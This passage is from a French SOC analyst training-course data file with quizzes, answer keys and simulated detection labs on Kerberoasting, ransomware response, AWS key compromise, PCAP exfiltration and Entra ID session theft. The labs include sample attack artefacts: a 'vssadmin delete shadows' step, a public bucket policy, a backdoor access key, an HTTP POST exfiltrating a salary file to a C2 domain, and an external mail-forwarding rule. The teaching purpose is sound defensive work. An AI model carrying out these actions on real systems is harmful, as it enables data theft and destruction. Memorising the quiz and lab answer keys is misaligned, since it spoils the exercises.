          label: 'Adresse IP du serveur C2 extraite du payload décodé',
          placeholder: 'ex: 185.220.101.42',
          acceptedAnswers: ['185.220.101.42'],
          hint: 'Utilisez le décodeur Base64 intégré.'
        }
      ]
    }
  },
  {
    id: 'mod-06-mitre-ad',
    number: 6,
    phase: 'Analyste SOC L2',
    title: 'MITRE ATT&CK, Active Directory & Kerberoasting',
    subtitle: 'Détecter Kerberoasting (Event ID 4769 RC4), dump LSASS et mouvements latéraux AD.',
    durationMinutes: 60,
    skills: ['MITRE ATT&CK', 'Active Directory', 'Kerberoasting 4769', 'Mouvement Latéral'],
    mentorIntro:
      'Bienvenue en SOC L2. Ici, l’attaquant est déjà dans le réseau. Votre mission : lire la Kill Chain dans Active Directory avant qu’il n’atteigne le groupe Domain Admins.',
    mentorPassDebrief:
      'Vous maîtrisez la détection Kerberoasting sur le contrôleur de domaine. C’est un marqueur fort d’un analyste L2 autonome.',
    passScorePercent: 75,
    sections: [
      {
        id: 'sec-06-kerb',
        title: 'Kerberoasting et détection via Event ID 4769',
        summary:
          'N’importe quel utilisateur authentifié du domaine peut demander un ticket TGS pour un compte de service doté d’un SPN, puis casser ce ticket hors ligne.',
        keyPoints: [
          'Event ID 4769 (Kerberos Service Ticket Operations) avec Ticket Encryption Type 0x17 (RC4-HMAC) est l’indicateur phare.',
          'Exclure les comptes machines se terminant par $ lors de la corrélation.',
          'Remédiation : migrer vers gMSA (Group Managed Service Accounts) et imposer AES256.'
        ],
        mentorWarning:
          'Un pic soudain de requêtes 4769 vers plusieurs SPN depuis un poste standard est un signal quasi-certain de Rubeus ou Impacket GetUserSPNs.'
      }
    ],
    theoryQuiz: [
      {
        id: 'q-m06-1',
        prompt: 'Quel Event ID Windows et quel type de chiffrement signalent typiquement un Kerberoasting ?',
        options: [
          'Event ID 4769 avec chiffrement 0x17 (RC4)',
          'Event ID 4625 avec Logon Type 2',
          'Event ID 1102 avec AES256',
          'Event ID 4720 avec DES'
        ],
        correctIndex: 0,
        explanation:
          'Les attaquants forcent souvent le downgrade RC4 (0x17) sur les tickets TGS (4769) pour accélérer le cassage hors ligne.'
      },
      {
        id: 'q-m06-2',
        prompt: 'Quelle contre-mesure élimine durablement le risque Kerberoasting sur les comptes de service ?',
        options: [
          'Utiliser des comptes gMSA avec mots de passe longs gérés automatiquement et AES256',
          'Désactiver Kerberos au profit de NTLMv1',
          'Placer les comptes de service dans Domain Admins',
          'Supprimer les journaux Security'
        ],
        correctIndex: 0,
        explanation: 'Les gMSA génèrent automatiquement des secrets aléatoires de 120 caractères renouvelés régulièrement.'
      },
      {
        id: 'q-m06-3',
        prompt: 'À quelle tactique MITRE ATT&CK appartient Kerberoasting (T1558.003) ?',
        options: ['Credential Access', 'Initial Access', 'Exfiltration', 'Impact'],
        correctIndex: 0,
        explanation: 'T1558.003 vise l’extraction d’identifiants de comptes de service (Credential Access).'
      }
    ],
    lab: {
      type: 'siem',
      consoleName: 'Sentinel AD Hunting — DC-PAR-01',
      alertTitle: 'Anomaly: High Volume Kerberos TGS RC4 Requests',
      scenarioBrief:
        'Un poste de développeur émet des requêtes Kerberos TGS inhabituelles en chiffrement 0x17 (RC4) vers des comptes de service SQL. Qualifiez l’attaque.',
      objectives: [
        'Repérer l’Event ID 4769 avec TicketEncryptionType=0x17',
        'Identifier le compte demandeur et le compte de service ciblé',
        'Valider la technique MITRE T1558.003 et le verdict'
      ],
      logs: [
        {
          id: 's06-1',
          timestamp: '2026-05-14 16:04:11',
          severity: 'INFO',
          host: 'DC-PAR-01',
          eventId: '4769',
          user: 'PC-RH-04$',
          srcIp: '10.10.40.12',
          action: 'TGS Request (0x12 AES256)',
          details: 'ServiceName=krbtgt TicketEncryptionType=0x12',
          raw: 'EventID=4769 TargetUserName=PC-RH-04$ ServiceName=krbtgt TicketEncryptionType=0x12'
        },
        {
          id: 's06-2',
          timestamp: '2026-05-14 16:08:40',
          severity: 'HIGH',
          host: 'DC-PAR-01',
          eventId: '4769',
          user: 't.morel',
          srcIp: '10.10.22.88',
          action: 'TGS Request (0x17 RC4)',
          details: 'ServiceName=svc_sql_prod TicketEncryptionType=0x17',
          raw: 'EventID=4769 TargetUserName=t.morel ServiceName=svc_sql_prod TicketEncryptionType=0x17 ClientIP=10.10.22.88',
          isMalicious: true
        },
        {
          id: 's06-3',
          timestamp: '2026-05-14 16:08:42',
          severity: 'HIGH',
          host: 'DC-PAR-01',
          eventId: '4769',
          user: 't.morel',
          srcIp: '10.10.22.88',
          action: 'TGS Request (0x17 RC4)',
          details: 'ServiceName=svc_erp_admin TicketEncryptionType=0x17',
          raw: 'EventID=4769 TargetUserName=t.morel ServiceName=svc_erp_admin TicketEncryptionType=0x17 ClientIP=10.10.22.88',
          isMalicious: true
        }
      ],
      mitreOptions: [
        { id: 'T1558.003', name: 'Kerberoasting', tactic: 'Credential Access', isCorrect: true },
        { id: 'T1053.005', name: 'Scheduled Task', tactic: 'Persistence', isCorrect: false }
      ],
      verdictOptions: [
        { id: 'tp-kerb', label: 'Vrai Positif — Kerberoasting actif : isoler 10.10.22.88 et renouveler les mots de passe SPN', isCorrect: true },
        { id: 'bp-kerb', label: 'Activité normale d’un développeur', isCorrect: false }
      ],
      questions: [
        {
          id: 'l06-user',
          label: 'Compte utilisateur demandant les tickets RC4',
          placeholder: 'ex: t.morel',
          acceptedAnswers: ['t.morel'],
          hint: 'Colonne Utilisateur sur les événements 4769 RC4.'
        },
        {
          id: 'l06-svc',
          label: 'Premier compte de service ciblé',
          placeholder: 'ex: svc_sql_prod',
          acceptedAnswers: ['svc_sql_prod'],
          hint: 'Champ ServiceName dans les logs.'
        }
      ]
    }
  },
  {
    id: 'mod-07-ir-ransomware',
    number: 7,
    phase: 'Analyste SOC L2',
    title: 'Réponse à Incident Ransomware (Playbook PICERL)',
    subtitle: 'Orchestrer Identification, Confinement, Éradication et Recouvrement sans déclencher de piège.',
    durationMinutes: 60,
    skills: ['PICERL / NIST', 'Crise Ransomware', 'Préservation Preuves', 'Gestion de Crise'],
    mentorIntro:
      'En crise ransomware, la précipitation détruit plus que l’attaquant. Si vous prévenez l’attaquant trop tôt ou si vous redémarrez un contrôleur de domaine avant d’avoir coupé la persistance, il rechiffrera tout.',
    mentorPassDebrief:
      'Maîtrise calme et ordonnée du playbook PICERL. Vous avez évité tous les pièges classiques de gestion de crise.',
    passScorePercent: 75,
    sections: [
      {
        id: 'sec-07-picerl',
        title: 'Méthodologie SANS PICERL en situation critique',
        summary:
          'Préparation, Identification, Confinement, Éradication, Recouvrement et Retour d’expérience (Lessons Learned) forment le squelette de toute réponse à incident.',
        keyPoints: [
          'Toujours vérifier l’intégrité des sauvegardes hors ligne (immuables) avant de parler de recouvrement.',
          'Couper les accès privilégiés et isoler les segments touchés avant d’éradiquer.',
          'Ne jamais négocier ni payer la rançon unilatéralement ; notifier le RSSI, la CNIL (72h si données perso) et l’ANSSI/CSIRT.'
        ],
        mentorWarning:
          'Ne communiquez jamais sur une crise active via une messagerie potentiellement compromise par l’attaquant (utilisez un canal hors-bande).'
      }
    ],
    theoryQuiz: [
      {
        id: 'q-m07-1',
        prompt: 'Dans le cycle SANS PICERL, quelle phase suit immédiatement l’Identification ?',
        options: ['Confinement (Containment)', 'Recouvrement', 'Lessons Learned', 'Déploiement marketing'],
        correctIndex: 0,
        explanation: 'L’ordre strict est Préparation → Identification → Confinement → Éradication → Recouvrement → Lessons Learned.'
      },
      {
        id: 'q-m07-2',
        prompt: 'En cas de fuite de données personnelles lors d’un ransomware en UE, quel est le délai légal de notification CNIL (RGPD) ?',
        options: ['72 heures', '30 jours', '6 mois', 'Aucun délai'],
        correctIndex: 0,
        explanation: 'L’article 33 du RGPD impose une notification à l’autorité de contrôle dans les 72 heures.'
      },
      {
        id: 'q-m07-3',
        prompt: 'Pourquoi utilise-t-on un canal hors-bande (out-of-band) durant la crise ?',
        options: [
          'Parce que l’attaquant peut surveiller la messagerie ou Teams internes compromis',
          'Pour réduire la facture téléphonique',
          'Pour éviter d’écrire un rapport',
          'Pour contourner le pare-feu'
        ],
        correctIndex: 0,
        explanation: 'Si l’attaquant lit les échanges de crise, il peut déclencher le chiffrement immédiatement.'
      }
    ],
    lab: {
      type: 'incident_response',
      incidentId: 'INC-2026-0419',
      title: 'Déploiement Ransomware LockCrypt sur serveur de fichiers',
      scenarioBrief:
        'Un ransomware chiffre actuellement le partage \\\\SRV-FILES-01\\Finance et tente de supprimer les clichés instantanés (vssadmin delete shadows). Exécutez les 4 étapes PICERL dans le bon ordre et évitez les pièges.',
      affectedAssets: [
        { host: 'SRV-FILES-01', role: 'Serveur de fichiers Finance', initialState: 'Chiffrement actif (.lck)' },
        { host: 'DC-PAR-01', role: 'Contrôleur de domaine', initialState: 'Sessions SMB suspectes détectées' },
        { host: 'NAS-BKP-OFFLINE', role: 'Sauvegarde immuable', initialState: 'Sain (hors réseau)' }
      ],
      objectives: [
        'Exécuter les étapes dans l’ordre Identification → Confinement → Éradication → Recouvrement',
        'Éviter les actions pièges (paiement rançon, redémarrage aveugle)'
      ],
      steps: [
        {
          id: 'ir-1',
          phase: 'Identification',
          label: 'Valider le périmètre (patient zéro, compte compromis et IOC) & activer le canal hors-bande',
          description: 'Cartographier les hôtes touchés et préserver les journaux EDR/SIEM avant toute modification.',
          expectedOrder: 1,
          successFeedback: 'Périmètre confirmé : compte svc_deploy compromis, 1 serveur de fichiers touché.'
        },
        {
          id: 'ir-trap-1',
          phase: 'Piège',
          label: 'Éteindre immédiatement tous les serveurs et contacter les attaquants sur leur portail Tor',
          description: 'Arrêt électrique brutal et ouverture de négociation directe.',
          isTrap: true,
          trapFeedback: 'Erreur grave : l’arrêt brutal détruit les clés/preuves en RAM et la négociation unilatérale est proscrite.'
        },
        {
          id: 'ir-2',
          phase: 'Confinement',
          label: 'Isoler SRV-FILES-01 via l’EDR, bloquer SMB sortant et désactiver svc_deploy',
          description: 'Stopper la propagation latérale sans couper la visibilité SOC.',
          expectedOrder: 2,
          successFeedback: 'Propagation stoppée net : DC-PAR-01 et les autres VLAN sont préservés.'
        },
        {
          id: 'ir-3',
          phase: 'Éradication',
          label: 'Supprimer la persistance (tâches planifiées, comptes créés), double rotation KRBTGT si AD touché',
          description: 'Éliminer toute porte dérobée avant toute restauration.',
          expectedOrder: 3,
          successFeedback: 'Mécanismes de persistance purgés et comptes privilégiés assainis.'
        },
        {
          id: 'ir-4',
          phase: 'Recouvrement',
          label: 'Reconstruire SRV-FILES-01 sainement et restaurer depuis NAS-BKP-OFFLINE sous surveillance renforcée',
          description: 'Remise en service progressive avec contrôle d’intégrité.',
          expectedOrder: 4,
          successFeedback: 'Service Finance restauré depuis une sauvegarde saine sans perte majeure.'
        }
      ],
      finalQuestion: {
        prompt: 'Pourquoi effectue-t-on une DOUBLE réinitialisation du mot de passe KRBTGT (espacée d’au moins 10h) après une compromission Domain Admin ?',
        options: [
          'Car Active Directory conserve le hash courant et le hash précédent (N-1) pour valider les tickets Kerberos',
          'Pour accélérer le chiffrement des sauvegardes',
          'Car Windows refuse une seule réinitialisation',
          'Uniquement pour renouveler les certificats TLS publics'
        ],
        correctIndex: 0,
        explanation:
          'Une seule rotation laisse le hash précédent valide pour les Golden Tickets ; la seconde rotation (après réplication AD) invalide définitivement les tickets forgés.'
      }
    }
  },
  {
    id: 'mod-08-cloud-aws',
    number: 8,
    phase: 'Analyste SOC L2',
    title: 'Investigation Cloud AWS CloudTrail, IAM & S3',
    subtitle: 'Détecter une clé IAM compromise, un CreateAccessKey suspect et un bucket S3 rendu public.',
    durationMinutes: 55,
    skills: ['AWS CloudTrail', 'IAM Privilege Escalation', 'S3 Security', 'Remédiation Cloud'],
    mentorIntro:
      'Dans le cloud, une clé AKIA oubliée dans un dépôt Git suffit à exposer toute la production en moins de 4 minutes. Apprenez à lire un événement CloudTrail JSON comme un livre ouvert.',
    mentorPassDebrief:
      'Remédiation Cloud AWS validée : clé révoquée, bucket S3 refermé et exfiltration stoppée.',
    passScorePercent: 75,
    sections: [
      {
        id: 'sec-08-cloudtrail',
        title: 'Anatomie d’une intrusion AWS dans CloudTrail',
        summary:
          'CloudTrail journalise chaque appel API AWS. Les attaquants suivent une séquence quasi mécanique après le vol d’une clé IAM.',
        keyPoints: [
          'GetCallerIdentity : reconnaissance initiale (« qui suis-je ? »).',
          'CreateAccessKey / AttachUserPolicy : persistance et élévation de privilèges IAM.',
          'PutBucketPolicy / PutPublicAccessBlock : exposition publique d’un bucket S3 avant exfiltration.',
          'StopLogging : tentative de sabotage de la journalisation CloudTrail.'
        ],
        mentorWarning:
          'Ne supprimez pas immédiatement un utilisateur IAM avant d’avoir désactivé ses clés et noté son AccessKeyId dans le dossier d’enquête.'
      }
    ],
    theoryQuiz: [
      {
        id: 'q-m08-1',
        prompt: 'Quel appel API CloudTrail est presque toujours le premier exécuté par un attaquant qui teste une clé IAM volée ?',
        options: ['sts:GetCallerIdentity', 'ec2:RebootInstances', 's3:DeleteBucket', 'rds:CreateDBSnapshot'],
        correctIndex: 0,
        explanation: 'sts:GetCallerIdentity permet à l’attaquant de vérifier instantanément la validité et l’identité de la clé.'
      },
      {
        id: 'q-m08-2',
        prompt: 'Quelle action CloudTrail indique qu’un attaquant tente d’aveugler le SOC AWS ?',
        options: ['cloudtrail:StopLogging', 'iam:ListUsers', 's3:GetObject', 'kms:ListKeys'],
        correctIndex: 0,
        explanation: 'StopLogging ou DeleteTrail coupe la visibilité d’audit sur le compte AWS.'
      },
      {
        id: 'q-m08-3',
        prompt: 'Quel contrôle S3 bloque globalement toute exposition publique accidentelle d’un bucket ?',
        options: ['S3 Block Public Access', 'S3 Glacier Deep Archive', 'AWS Cost Explorer', 'Amazon Route 53'],
        correctIndex: 0,
        explanation: 'S3 Block Public Access surcharge les ACL et politiques de bucket pour interdire tout accès public.'
      }
    ],
    lab: {
      type: 'cloud_audit',
      accountLabel: 'aws-prod-bastion (491028374651)',
      scenarioBrief:
        'GuardDuty alerte sur une utilisation anormale d’une clé IAM depuis une IP Tor. Analysez les événements CloudTrail JSON, appliquez les remédiations critiques et répondez aux questions.',
      objectives: [
        'Identifier l’AccessKeyId compromis et l’IP attaquante dans CloudTrail',
        'Repérer le bucket S3 rendu public',
        'Appliquer toutes les actions de remédiation obligatoires'
      ],
      events: [
        {
          id: 'ct-1',
          eventTime: '2026-05-14T08:11:02Z',
          eventName: 'GetCallerIdentity',
          eventSource: 'sts.amazonaws.com',
          userIdentity: 'ci-deploy-bot',
          accessKeyId: 'AKIA4910MOCKEXPOSED9',
          sourceIPAddress: '198.98.56.142',
          region: 'eu-west-3',
          risk: 'SUSPECT',
          rawJson:
            '{"eventName":"GetCallerIdentity","userIdentity":{"userName":"ci-deploy-bot","accessKeyId":"AKIA4910MOCKEXPOSED9"},"sourceIPAddress":"198.98.56.142"}'
        },
        {
          id: 'ct-2',
          eventTime: '2026-05-14T08:12:19Z',
          eventName: 'CreateAccessKey',
          eventSource: 'iam.amazonaws.com',
          userIdentity: 'ci-deploy-bot',
          accessKeyId: 'AKIA4910MOCKEXPOSED9',
          sourceIPAddress: '198.98.56.142',
          region: 'us-east-1',
          risk: 'CRITIQUE',
          rawJson:
            '{"eventName":"CreateAccessKey","requestParameters":{"userName":"admin-backup"},"sourceIPAddress":"198.98.56.142"}'
        },
        {
          id: 'ct-3',
          eventTime: '2026-05-14T08:13:45Z',
          eventName: 'PutBucketPolicy',
          eventSource: 's3.amazonaws.com',
          userIdentity: 'ci-deploy-bot',
          accessKeyId: 'AKIA4910MOCKEXPOSED9',
          sourceIPAddress: '198.98.56.142',
          region: 'eu-west-3',
          risk: 'CRITIQUE',
          rawJson:
            '{"eventName":"PutBucketPolicy","requestParameters":{"bucketName":"bastion-clients-exports","bucketPolicy":{"Statement":[{"Effect":"Allow","Principal":"*","Action":"s3:GetObject"}]}}}'
        }
      ],
      remediationControls: [
        {
          id: 'rem-key',
          resource: 'IAM Key AKIA4910MOCKEXPOSED9',
          currentState: 'Active (compromise)',
          actionLabel: 'Révoquer la clé IAM',
          remediatedState: 'Inactive / Révoquée',
          required: true
        },
        {
          id: 'rem-s3',
          resource: 'S3 bastion-clients-exports',
          currentState: 'Public (Principal: *)',
          actionLabel: 'Activer Block Public Access',
          remediatedState: 'Privé verrouillé',
          required: true
        },
        {
          id: 'rem-backdoor',
          resource: 'IAM admin-backup (clé backdoor)',
          currentState: 'Clé fraîchement créée',
          actionLabel: 'Supprimer la clé backdoor',
          remediatedState: 'Clé backdoor purgée',
          required: true
        },
        {
          id: 'rem-cloudtrail',
          resource: 'CloudTrail prod-trail',
          currentState: 'Actif (chiffré KMS)',
          actionLabel: 'Désactiver CloudTrail',
          remediatedState: 'Désactivé (ERREUR)',
          required: false
        }
      ],
      questions: [
        {
          id: 'l08-key',
          label: 'Identifiant AccessKeyId compromis',
          placeholder: 'ex: AKIA...',
          acceptedAnswers: ['AKIA4910MOCKEXPOSED9'],
          hint: 'Visible sur les 3 événements CloudTrail.'
        },
        {
          id: 'l08-bucket',
          label: 'Nom du bucket S3 exposé publiquement',
          placeholder: 'ex: mon-bucket',
          acceptedAnswers: ['bastion-clients-exports'],
          hint: 'Inspectez le JSON brut de PutBucketPolicy.'
        }
      ]
    }
  },
  {
    id: 'mod-09-pcap',
    number: 9,
    phase: 'Analyste SOC L2',
    title: 'Analyse Réseau PCAP & Forensique Wireshark',
    subtitle: 'Reconstituer un flux TCP, détecter un tunneling DNS et extraire un fichier exfiltré.',
    durationMinutes: 60,
    skills: ['Wireshark / PCAP', 'Follow TCP Stream', 'Beaconing HTTP', 'DNS Tunneling'],
    mentorIntro:
      'Quand l’EDR a été aveuglé ou absent sur un équipement réseau, les paquets ne mentent jamais. Savoir lire une capture PCAP est le marqueur d’un vrai analyste L2.',
    mentorPassDebrief:
      'Analyse PCAP impeccable : vous avez remonté le domaine C2, le User-Agent suspect et la donnée exfiltrée dans le flux TCP.',
    passScorePercent: 75,
    sections: [
      {
        id: 'sec-09-pcap',
        title: 'Repérer C2 et exfiltration dans une capture réseau',
        summary:
          'Dans Wireshark, filtrez par protocole (dns, http, tcp.stream eq X) et suivez le flux TCP pour reconstituer les échanges en clair.',
        keyPoints: [
          'Requêtes DNS vers des sous-domaines très longs en hexadécimal/Base64 = DNS Tunneling (exfiltration ou C2).',
          'POST HTTP réguliers vers une IP nue ou un domaine récent avec User-Agent inhabituel = Beaconing C2.',
          'Inspecter les en-têtes HTTP (Host, User-Agent, URI) et la charge utile POST.'
        ],
        mentorWarning:
          'Un faible volume de données envoyé toutes les 60 secondes de manière régulière est souvent plus dangereux qu’un gros pic ponctuel.'
      }
    ],
    theoryQuiz: [
      {
        id: 'q-m09-1',
        prompt: 'Quel symptôme dans une capture DNS trahit un tunneling DNS ?',
        options: [
          'Des sous-domaines anormalement longs contenant des chaînes encodées vers un même domaine',
          'Une résolution unique de www.google.com',
          'Une réponse NXDOMAIN isolée',
          'Un échange DHCP Discover'
        ],
        correctIndex: 0,
        explanation: 'Le tunneling encode les données dans les labels de sous-domaines DNS (ex: 4a6f686e.c2-tunnel.net).'
      },
      {
        id: 'q-m09-2',
        prompt: 'Quelle fonction Wireshark reconstitue l’échange complet d’une session HTTP ?',
        options: ['Follow TCP Stream', 'Ping Sweep', 'ARP Poison', 'Traceroute'],
        correctIndex: 0,
        explanation: 'Follow TCP Stream réassemble l’ensemble des segments TCP d’une conversation dans l’ordre.'
      },
      {
        id: 'q-m09-3',
        prompt: 'Quel filtre Wireshark affiche uniquement les requêtes HTTP POST ?',
        options: ['http.request.method == "POST"', 'tcp.port == 53', 'dns.qry.type == 1', 'icmp.type == 8'],
        correctIndex: 0,
        explanation: 'http.request.method == "POST" isole toutes les soumissions POST HTTP.'
      }
    ],
    lab: {
      type: 'pcap',
      captureFile: 'capture_wks_rh_07.pcap',
      scenarioBrief:
        'Un poste RH génère des requêtes HTTP et DNS anormales la nuit. Inspectez les paquets, suivez le flux TCP suspect et extrayez les indicateurs clés.',
      objectives: [
        'Repérer la résolution DNS du domaine C2',
        'Suivre le flux TCP (stream-2) contenant l’exfiltration HTTP POST',
        'Extraire le domaine C2 et le nom du fichier exfiltré'
      ],
      packets: [
        {
          no: 1,
          time: '0.000',
          src: '10.10.40.7',
          dst: '10.10.1.53',
          protocol: 'DNS',
          length: 84,
          info: 'Standard query A cdn-update-metrics.top',
          layers: ['Ethernet II', 'IPv4 10.10.40.7 -> 10.10.1.53', 'UDP 53', 'DNS Query: cdn-update-metrics.top'],
          payloadAscii: 'Query A cdn-update-metrics.top',
          suspicious: true
        },
        {
          no: 2,
          time: '0.024',
          src: '10.10.1.53',
          dst: '10.10.40.7',
          protocol: 'DNS',
          length: 100,
          info: 'Standard query response A 94.156.71.18',
          layers: ['Ethernet II', 'IPv4 10.10.1.53 -> 10.10.40.7', 'UDP 53', 'DNS Answer: 94.156.71.18'],
          payloadAscii: 'Answer cdn-update-metrics.top -> 94.156.71.18',
          suspicious: true
        },
        {
          no: 3,
          time: '0.112',
          src: '10.10.40.7',
          dst: '94.156.71.18',
          protocol: 'HTTP',
          length: 512,
          info: 'POST /gate/upload.php HTTP/1.1',
          layers: ['Ethernet II', 'IPv4 10.10.40.7 -> 94.156.71.18', 'TCP 49812 -> 80', 'HTTP POST /gate/upload.php'],
          payloadAscii:
            'POST /gate/upload.php HTTP/1.1\nHost: cdn-update-metrics.top\nUser-Agent: BeaconAgent/2.1\nX-File: salaires_2026.xlsx',
          streamId: 'stream-2',
          suspicious: true
        },
        {
          no: 4,
          time: '1.204',
          src: '10.10.40.7',
          dst: '13.107.42.14',
          protocol: 'TLS',
          length: 192,
          info: 'Client Hello (SNI=outlook.office365.com)',
          layers: ['Ethernet II', 'IPv4', 'TCP 443', 'TLSv1.3 Client Hello'],
          payloadAscii: 'SNI: outlook.office365.com',
          streamId: 'stream-1'
        }
      ],
      tcpStreams: {
        'stream-1': {
          title: 'TCP Stream #1 — TLS Microsoft 365 (Légitime)',
          content: '[Flux TLS 1.3 chiffré vers outlook.office365.com — trafic normal]'
        },
        'stream-2': {
          title: 'TCP Stream #2 — Exfiltration HTTP vers 94.156.71.18',
          content:
            'POST /gate/upload.php HTTP/1.1\nHost: cdn-update-metrics.top\nUser-Agent: BeaconAgent/2.1\nX-Host: WKS-RH-07\nX-File: salaires_2026.xlsx\nContent-Length: 48210\n\n[PK.. données archive exfiltrée]\n\nHTTP/1.1 200 OK\nX-Cmd: sleep 300'
        }
      },
      questions: [
        {
          id: 'l09-domain',
          label: 'Domaine C2 contacté par le poste RH',
          placeholder: 'ex: example.top',
          acceptedAnswers: ['cdn-update-metrics.top', 'cdn-update-metrics[.]top'],
          hint: 'Inspectez le paquet DNS #1 ou le Host du Stream #2.'
        },
        {
          id: 'l09-file',
          label: 'Nom du fichier exfiltré dans l’en-tête X-File',
          placeholder: 'ex: fichier.xlsx',
          acceptedAnswers: ['salaires_2026.xlsx'],
          hint: 'Ouvrez le TCP Stream #2.'
        }
      ]
    }
  },
  {
    id: 'mod-10-sentinel-entra',
    number: 10,
    phase: 'Analyste SOC L2',
    title: 'Microsoft Sentinel, Entra ID & Contournement MFA',
    subtitle: 'Détecter un voyage impossible, une fatigue MFA et un vol de session AiTM sur Microsoft 365.',
    durationMinutes: 55,
    skills: ['Microsoft Sentinel', 'Entra ID SigninLogs', 'AiTM / MFA Fatigue', 'Révocation Sessions'],
    mentorIntro:
      'La MFA par notification Push ou SMS n’est plus infaillible : entre le MFA Fatigue et les proxys Adversary-in-the-Middle (Evilginx), un analyste L2 doit savoir traquer les SigninLogs Entra ID.',
    mentorPassDebrief:
      'Excellente corrélation Entra ID : vous avez détecté la session volée et exigé la révocation des jetons de rafraîchissement.',
    passScorePercent: 75,
    sections: [
      {
        id: 'sec-10-aitm',
        title: 'Détecter AiTM et vol de cookie de session dans Entra ID',
        summary:
          'Lors d’un phishing AiTM, la victime valide réellement sa MFA, mais le proxy attaquant intercepte le cookie de session et crée aussitôt une règle de boîte aux lettres ou un nouvel appareil MFA.',
        keyPoints: [
          'Portail unifié Microsoft Defender (Unified SecOps Platform) : Microsoft Sentinel est désormais intégré nativement dans le portail Microsoft Defender XDR pour corréler identités Entra ID, endpoints, e-mails et logs SIEM en une seule file d’incidents.',
          'Signaux forts : voyage impossible, IP de datacenter/hébergeur (ASN non résidentiel), ajout immédiat d’une règle Inbox "Delete / Forward".',
          'Changer le mot de passe NE SUFFIT PAS : il faut impérativement révoquer les Refresh Tokens (Revoke-MgUserSignInSession).',
          'Défense durable : MFA résistante au phishing (FIDO2 / Passkeys liés au domaine) et stratégie Conditional Access Token Protection.'
        ],
        mentorWarning:
          'Vérifiez toujours les règles de transfert Outlook, les nouveaux appareils MFA enregistrés et les applications OAuth consenties après toute compromission Microsoft 365.'
      }
    ],
    theoryQuiz: [
      {
        id: 'q-m10-1',
        prompt: 'Pourquoi la réinitialisation du mot de passe seule ne suffit-elle pas après un vol de session AiTM ?',
        options: [
          'Les jetons de session / Refresh Tokens déjà émis peuvent rester actifs tant qu’ils ne sont pas révoqués',
          'Entra ID met 15 jours à synchroniser les mots de passe',
          'Les attaquants ne se connectent jamais avec des cookies',
          'Cela verrouille tout le tenant'
        ],
        correctIndex: 0,
        explanation: 'Il faut révoquer explicitement toutes les sessions actives et Refresh Tokens Entra ID.'
      },
      {
        id: 'q-m10-2',
        prompt: 'Quelle méthode MFA résiste intrinsèquement aux attaques Adversary-in-the-Middle (AiTM) ?',
        options: ['Clé FIDO2 / Passkey (WebAuthn)', 'SMS OTP', 'Notification Push simple Oui/Non', 'Appel vocal'],
        correctIndex: 0,
        explanation: 'WebAuthn/FIDO2 lie cryptographiquement l’authentification au nom de domaine légitime.'
      },
      {
        id: 'q-m10-3',
        prompt: 'Quelle table Microsoft Sentinel (également interrogée en KQL dans le portail unifié Microsoft Defender XDR) contient les connexions utilisateurs Entra ID ?',
        options: ['SigninLogs', 'CommonSecurityLog', 'Syslog', 'Perf'],
        correctIndex: 0,
        explanation: 'SigninLogs enregistre toutes les authentifications interactives sur Microsoft Entra ID et se corrèle avec Defender XDR.'
      }
    ],
    lab: {
      type: 'siem',
      consoleName: 'Microsoft Defender XDR + Sentinel (Unified SecOps) — Entra ID',
      alertTitle: 'Impossible Travel + Suspicious Inbox Forwarding Rule',
      scenarioBrief:
        'Un compte commercial connecté depuis Lyon apparaît 12 minutes plus tard depuis un hébergeur aux Pays-Bas, puis ajoute une règle de transfert silencieux sur sa messagerie.',
      objectives: [
        'Corréler les événements SigninLogs et OfficeActivity',
        'Identifier l’IP d’hébergeur suspecte et la règle malveillante',
        'Choisir la technique MITRE et le plan de confinement complet'
      ],
      logs: [
        {
          id: 's10-1',
          timestamp: '2026-05-14 09:05:10',
          severity: 'INFO',
          host: 'EntraID',
          eventId: 'SigninLogs',
          user: 'n.garnier@bastion-corp.fr',
          srcIp: '90.84.12.55',
          action: 'Login Success (Lyon, FR)',
          details: 'App=Outlook Desktop MFA=Satisfied',
          raw: 'Table=SigninLogs User=n.garnier@bastion-corp.fr Location=Lyon,FR IP=90.84.12.55'
        },
        {
          id: 's10-2',
          timestamp: '2026-05-14 09:17:44',
          severity: 'HIGH',
          host: 'EntraID',
          eventId: 'SigninLogs',
          user: 'n.garnier@bastion-corp.fr',
          srcIp: '185.107.56.201',
          action: 'Login Success (Amsterdam, NL — ASN Hosting)',
          details: 'Session Token Replay (AiTM suspected)',
          raw: 'Table=SigninLogs User=n.garnier@bastion-corp.fr Location=Amsterdam,NL IP=185.107.56.201 Risk=High',
          isMalicious: true
        },
        {
          id: 's10-3',
          timestamp: '2026-05-14 09:19:02',
          severity: 'CRITICAL',
          host: 'ExchangeOnline',
          eventId: 'New-InboxRule',
          user: 'n.garnier@bastion-corp.fr',
          srcIp: '185.107.56.201',
          action: 'Rule Created: "AutoArchive"',
          details: 'Move messages containing "Facture" or "RIB" to RSS Feeds & Forward to ext-drop@proton-mail-box.org',
          raw: 'Operation=New-InboxRule RuleName=AutoArchive ForwardTo=ext-drop@proton-mail-box.org',
          isMalicious: true
        }
      ],
      mitreOptions: [
        { id: 'T1539', name: 'Steal Web Session Cookie (AiTM)', tactic: 'Credential Access', isCorrect: true },
        { id: 'T1498', name: 'Network Denial of Service', tactic: 'Impact', isCorrect: false }
      ],
      verdictOptions: [
        {
          id: 'tp-m365',
          label: 'Vrai Positif — Révoquer sessions/Refresh Tokens, reset MDP, supprimer règle AutoArchive',
          isCorrect: true
        },
        { id: 'fp-vpn', label: 'Faux Positif — Utilisateur en déplacement', isCorrect: false }
      ],
      questions: [
        {
          id: 'l10-ip',
          label: 'IP suspecte localisée à Amsterdam',
          placeholder: 'ex: 185.107.56.201',
          acceptedAnswers: ['185.107.56.201'],
          hint: 'Visible dans SigninLogs et OfficeActivity.'
        },
        {
          id: 'l10-rule',
          label: 'Nom de la règle Exchange malveillante créée',
          placeholder: 'ex: AutoArchive',
          acceptedAnswers: ['AutoArchive'],
          hint: 'Consultez l’événement New-InboxRule.'
        }
      ]
    }
  },
  {
    id: 'mod-11-threat-intel',
    number: 11,
    phase: 'Analyste SOC L2',
    title: 'Cyber Threat Intelligence (CTI) & Pivot sur Infrastructure C2',
    subtitle: 'Enrichir un hash malveillant, pivoter vers l’infrastructure C2 et relier une campagne APT.',
    durationMinutes: 60,
    skills: ['CTI & Pivoting', 'Pyramide de la Douleur', 'IOC Enrichment', 'Attribution prudente'],
    mentorIntro:
      'Bloquer un seul hash SHA-256 ne ralentit un attaquant que de 5 secondes. Le vrai travail CTI consiste à pivoter du hash vers le domaine, l’IP, le certificat et surtout les TTPs.',
    mentorPassDebrief:
